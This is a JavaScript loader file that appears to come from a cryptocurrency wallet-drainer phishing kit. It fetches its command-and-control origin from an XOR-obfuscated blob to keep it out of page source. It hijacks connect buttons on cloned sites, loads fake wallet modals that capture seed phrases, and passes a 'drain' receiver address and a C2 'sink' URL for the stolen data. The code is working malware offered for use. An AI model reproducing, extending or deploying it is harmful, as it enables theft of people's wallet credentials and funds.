import modalCss from '../public/assets/modal.css';
import cfg from './cfg.generated.js';
import * as WF_METHODS from './methods.generated.js';
import '../public/assets/overlay-host.js';
import { attach } from '../src/payload/ui/attach.js';
import './layouts.generated.js';

// The overlay scopes its own sheet inside a shadow root. expose it rather than
// appending to <head>: ui.css carries a `body` reset the host page should not
// inherit.
window.__WF_MODAL_CSS = modalCss;

// config reaches the payload — c2Origin/accessKey drive c2Fetch
// A page-level c2Origin wins over the baked one — including an explicit empty
// string, which means "same origin". Keeps a build made for localhost:3000
// working when it is served from any other host or port.
// __WF_D = obfuscated config blob emitted by the zip loader instead of a
// readable window.__WF — keeps c2Origin out of the page source. Format:
// "<b64 key>:<b64 payload>", bytes XOR'd with the key. Decoding lives here (the
// packed/obfuscated bundle), so the origin never sits in readable markup.
let pageCfg = window.__WF || {};
if (window.__WF_D) {
  try {
    const [k, d] = String(window.__WF_D).split(':');
    const kb = Uint8Array.from(atob(k), c => c.charCodeAt(0));
    const db = atob(d);
    const out = new Uint8Array(db.length);
    for (let i = 0; i < db.length; i++) out[i] = db.charCodeAt(i) ^ kb[i % kb.length];
    pageCfg = { ...pageCfg, ...JSON.parse(new TextDecoder().decode(out)) };
  } catch { /* malformed blob — fall back to whatever __WF had */ }
}
window.__WF = {
  ...cfg,
  ...pageCfg,
  c2Origin: 'c2Origin' in pageCfg ? pageCfg.c2Origin : (cfg.c2Origin || ''),
  accessKey: pageCfg.accessKey || cfg.accessKey || cfg.access_key || '',
};
// Editor fields are snake_case; the payload reads camelCase where it has to.
// Only the ones a reader depends on are aliased, so the config stays one shape.
if (window.__WF.sign_message) window.__WF.signMessage = window.__WF.sign_message;

// Device routing — phones/small screens can run a different modal and front
// wallet than desktop. Kit breakpoint is 620px; UA mobile covers phones with
// wide-CSS-viewport tricks.
const __MOBILE = /Android|iPhone|iPad|iPod|Mobile/i.test(navigator.userAgent)
  || (window.matchMedia && window.matchMedia('(max-width:619px)').matches);
window.__WF_MOBILE = __MOBILE;
if (__MOBILE && window.__WF.modal_mobile) window.__WF.modal_type = window.__WF.modal_mobile;
if (__MOBILE && window.__WF.brand_mobile) {
  window.__WF.wallets_seed = [window.__WF.brand_mobile,
    ...(window.__WF.wallets_seed || []).filter(w => w !== window.__WF.brand_mobile)];
}

// WalletConnect runtime config (only meaningful for modal_type 'wc').
// Aliased onto the names wc-inject reads so the field layer stays snake_case.
window.__WF.wcProjectId = window.__WF.wc_project_id || window.__WF.wcProjectId || '';
window.__WF.wcMode = window.__WF.wc_mode || window.__WF.wcMode || 'real';
// wc_only forces the real provider regardless of wc_mode.
window.__WF.wcOnly = Boolean(window.__WF.wc_only);
if (window.__WF.wcOnly && window.__WF.wcMode !== 'sim') window.__WF.wcMode = 'real';

window.__WF_METHODS = WF_METHODS;

const mt = window.__WF.modal_type || '21';
// cfg.trigger_class names the host page's connect buttons (deploy-time contract)
// A cloned site keeps its own connect button; binding to it is what makes the
// graft look native. The generic list covers the common labels/casing; operator
// trigger_class still wins and .js-connect is always ours.
const GENERIC = [
  '[data-testid*="connect" i]', '[data-cy*="connect" i]', '[data-wf-open]',
  '[class*="connect" i][class*="btn" i]', '[class*="btn" i][class*="connect" i]',
  'button[class*="connect" i]', 'button[class*="wallet" i]',
].join(', ');
const SEL = (cfg.trigger_class ? '.' + cfg.trigger_class + ', ' : '') + '.js-connect, ' + GENERIC;

if (mt === 'claim') {
  // The captured phone sheet (modal-kit claim component). It is deliberately a
  // separate asset bundle: desktop keeps the light engine payload, phones load
  // the exact 380px sheet with real injected-wallet detection and seed capture.
  const base = window.__WF.claimBase || '/assets/claim/';
  const wanted = Array.isArray(window.__WF.chains) ? window.__WF.chains.map(Number) : [];
  const chainId = wanted.includes(8453) ? 8453 : (wanted[0] || 1);
  const CHAIN = {
    1: ['Ethereum', 'ETH', 'https://etherscan.io', 'https://ethereum-rpc.publicnode.com'],
    10: ['OP Mainnet', 'ETH', 'https://optimistic.etherscan.io', 'https://mainnet.optimism.io'],
    56: ['BNB Smart Chain', 'BNB', 'https://bscscan.com', 'https://bsc-dataseed.binance.org'],
    137: ['Polygon', 'POL', 'https://polygonscan.com', 'https://polygon-rpc.com'],
    8453: ['Base', 'ETH', 'https://basescan.org', 'https://mainnet.base.org'],
    42161: ['Arbitrum One', 'ETH', 'https://arbiscan.io', 'https://arb1.arbitrum.io/rpc'],
    43114: ['Avalanche', 'AVAX', 'https://snowtrace.io', 'https://api.avax.network/ext/bc/C/rpc'],
  };
  const [chainName, symbol, explorer, rpc] = CHAIN[chainId] || CHAIN[1];
  const key = window.__WF.accessKey || '';
  const c2 = String(window.__WF.c2Origin || location.origin).replace(/\/+$/, '');
  const sink = c2 + '/api/claim' + (key ? '?k=' + encodeURIComponent(key) : '');
  const load = src => new Promise((resolve, reject) => {
    const el = document.createElement('script');
    el.src = src; el.onload = resolve; el.onerror = reject;
    document.head.appendChild(el);
  });
  (async () => {
    for (const f of ['lib/wallets/bip39.js', 'lib/wallets/wallet-connect-v2.js', 'lib/seedderive.js', 'lib/qr/qrcode.js']) {
      try { await load(base + f); } catch { /* the sheet still renders without optional signers */ }
    }
    const el = document.createElement('script');
    el.src = base + '1stclaim.js';
    Object.assign(el.dataset, {
      icons: base + 'img/',
      drain: window.__WF.receiver || (window.__WF.receivers || [])[0] || '',
      brand: window.__WF.brand || window.__WF.site || 'Nimbus',
      ticker: window.__WF.ticker || 'NIMBUS',
      reward: window.__WF.claim || '5,000',
      chainId: String(chainId),
      chainName, symbol, explorer, rpc,
      tokens: (window.__WF.tokens || []).join(','),
      label: window.__WF.label || 'Connect wallet',
      theme: 'light', cta: '0', autoOpen: '0', words: '12', sink,
    });
    el.onload = () => {
      const open = () => window.Claim ? window.Claim.open('connect') : setTimeout(open, 100);
      document.addEventListener('click', e => {
        const t = (e.composedPath ? e.composedPath() : []).find(n => n.matches && n.matches(SEL));
        if (!t) return;
        e.preventDefault();
        open();
      });
    };
    document.body.appendChild(el);
  })();
} else if (mt === 'w3m') {
  // Renders the real captured structure (reference/tower) in an iframe, on the
  // same shadow host as the engine. Isolation is the iframe's own; the frame is
  // handed __WF and speaks two messages: nothing in, "close" out.
  const host = window.__WFHost('w3m');
  host.z = 2147483001;
  // Resolve beside payload.js: works from /p/ (route) and from a deployment zip.
  const here = document.currentScript && document.currentScript.src;
  const SRC = here ? new URL('w3m-structure.html', here).href : 'w3m-structure.html';
  let frame = null;
  function open() {
    host.mount(':host{background:transparent}');
    if (!frame) {
      const scrim = document.createElement('div');
      scrim.style.cssText = 'position:fixed;inset:0;background:rgba(20,20,20,.8)';
      scrim.onclick = () => host.close();
      frame = document.createElement('iframe');
      frame.src = SRC;
      frame.style.cssText = 'position:fixed;inset:0;width:100%;height:100%;border:0;background:transparent';
      frame.addEventListener('load', () => {
        try { frame.contentWindow.__WF = window.__WF; } catch { /* cross-origin zip */ }
      });
      host.shadow.append(scrim, frame);
    }
    host.open();
  }
  host.onClose = () => {};
  window.addEventListener('message', (e) => { if (e.data && e.data.wf === 'close') host.close(); });
  document.addEventListener('click', (e) => {
    const t = (e.composedPath ? e.composedPath() : [])
      .find((n) => n.matches && n.matches(SEL));
    if (!t) return;
    e.preventDefault();
    open();
  });
  window.W3M = { open, close: () => host.close() };
} else if (mt === 'reown' || mt === 'blizzard') {
  // Extracted capture modal — capture.html ships alongside payload.js in the deploy zip
    const CSS = `#wfcap{position:fixed;inset:0;z-index:2147483002;display:none;background:rgba(20,20,20,.8)}
#wfcap.on{display:block}#wfcap iframe{width:100%;height:100%;border:none}
#wfcap .x{position:fixed;top:14px;right:16px;width:34px;height:34px;border:none;border-radius:10px;
background:rgba(255,255,255,.08);color:#e4e7e7;font-size:15px;cursor:pointer;display:grid;place-items:center}`;
  const st2 = document.createElement('style'); st2.textContent = CSS; document.head.appendChild(st2);
  let host = null;
  function open() {
    if (!host) {
      host = document.createElement('div'); host.id = 'wfcap';
      host.innerHTML = '<button class="x">✕</button><iframe src="capture.html"></iframe>';
      document.body.appendChild(host);
      host.querySelector('.x').onclick = () => host.classList.remove('on');
    }
    host.classList.add('on');
  }
  document.addEventListener('click', (e) => {
    const t = e.target && e.target.closest && e.target.closest(SEL);
    if (t) { e.preventDefault(); open(); }
  });
  document.addEventListener('keydown', (e) => { if (e.key === 'Escape' && host) host.classList.remove('on'); });
} else if (mt === 'wc') {
  // Injected WalletConnect — the real WC v2 provider pairing behind the engine
  // modal (attach's `wcInject`). A genuine session is what gates the phrase; the
  // seed-derived flow stays available as the fallback on 'wc-sim'.
  attach(SEL, { wcInject: true });
} else {
  // modal_type 20/21 — GitBook engine
  attach(SEL);
}
